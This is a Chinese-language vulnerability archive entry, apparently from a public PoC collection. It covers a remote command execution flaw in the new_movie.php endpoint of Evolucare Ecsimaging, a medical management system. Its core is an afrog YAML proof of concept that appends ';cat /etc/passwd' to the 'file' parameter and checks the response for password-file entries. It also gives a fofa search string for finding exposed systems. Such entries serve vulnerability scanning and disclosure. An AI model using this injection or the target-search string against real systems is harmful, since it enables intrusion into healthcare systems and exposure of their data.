---
title: 'evolucare-ecsimaging-new-movie-rce: Evolucare Ecsimaging new_movie.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Evolucare Ecsimaging
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/evolucare-ecsimaging-new-movie-rce.yaml
biupoc_url: https://poc.biu.life/ti/kYgRhIE8cKXMzmzSOG8NmPhnub3QBGpv_8cT0rZ6UIFIl8Ahgzru2zwLaiZcajWiZtQaqMNkXfhjV1wRl_XnBYwY8wpuWBrQtmhKPProenRz8pKDcYtTbm9wQowpkmEdwbDiHGPpXXM
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Evolucare-Ecsimaging-new_movie.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/78665.html
- https://cve.imfht.com/poc_detail/bcba6e671b4e441a1a1ae22a06d8bcf453b70e98
- https://github.com/Threekiii/Awesome-POC
- https://github.com/only-sunny/Vuln-POC
- https://cn-sec.com/archives/tag/evolucare
- https://www.saury.net/author/3/page/10?tab=post&orderby=date&status=forum_post
---

# evolucare-ecsimaging-new-movie-rce: Evolucare Ecsimaging new_movie.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kYgRhIE8cKXMzmzSOG8NmPhnub3QBGpv_8cT0rZ6UIFIl8Ahgzru2zwLaiZcajWiZtQaqMNkXfhjV1wRl_XnBYwY8wpuWBrQtmhKPProenRz8pKDcYtTbm9wQowpkmEdwbDiHGPpXXM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Evolucare Ecsimaging
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EVOLUCARE ECSimage是一款国外使用的医疗管理系统，研究发现其new_movie.php接口中存在命令注入漏洞,攻击者可利用该漏洞获取系统敏感信息等.漏洞影响:EVOLUCARE Evolucare Ecsimaging 6.21.5fofa: body="ECSimaging"

## PoC

```yaml
id: evolucare-ecsimaging-new-movie-rce

info:
  name: Evolucare Ecsimaging new_movie.php 远程命令执行漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    EVOLUCARE ECSimage是一款国外使用的医疗管理系统，研究发现其new_movie.php接口中存在命令注入漏洞,攻击者可利用该漏洞获取系统敏感信息等.漏洞影响:EVOLUCARE Evolucare Ecsimaging 6.21.5
    fofa: body="ECSimaging"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Evolucare%20Ecsimaging%20new_movie.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  tags: evolucare,ecsimaging,rce
  created: 2023/11/14

rules:
  r0:
    request:
      method: GET
      path: /new_movie.php?studyUID=1&start=2&end=2&file=1;cat+/etc/passwd
    expression: response.status == 200  &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_evolucare-ecsimaging-new-movie-rce-evolucare-ecsimaging-new-movie-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_evolucare-ecsimaging-new-movie-rce-evolucare-ecsimaging-new-movie-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/evolucare-ecsimaging-new-movie-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Evolucare-Ecsimaging-new_movie.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/78665.html
- https://cve.imfht.com/poc_detail/bcba6e671b4e441a1a1ae22a06d8bcf453b70e98
- https://github.com/Threekiii/Awesome-POC
- https://github.com/only-sunny/Vuln-POC
- https://cn-sec.com/archives/tag/evolucare
- https://www.saury.net/author/3/page/10?tab=post&orderby=date&status=forum_post
